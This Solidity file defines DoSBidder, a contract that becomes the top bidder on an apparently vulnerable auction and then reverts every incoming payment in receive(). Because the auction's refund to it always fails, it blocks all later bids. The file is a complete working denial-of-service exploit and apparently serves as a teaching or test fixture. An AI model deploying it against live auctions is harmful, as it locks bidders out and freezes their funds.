// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableAuction {
    function bid() external payable;
    function highestBidder() external view returns (address);
    function highestBid() external view returns (uint256);
}

/**
 * @title DoSBidder
 * @dev Malicious contract that blocks auction by reverting on receive()
 * When it's the highest bidder and someone outbids, the refund transfer
 * reverts, blocking all future bids.
 */
contract DoSBidder {
    IVulnerableAuction public target;

    constructor(address _target) {
        target = IVulnerableAuction(_target);
    }

    function becomeHighestBidder() external payable {
        target.bid{value: msg.value}();
    }

    // Malicious fallback - always reverts
    receive() external payable {
        revert("Intentional revert to block auction");
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}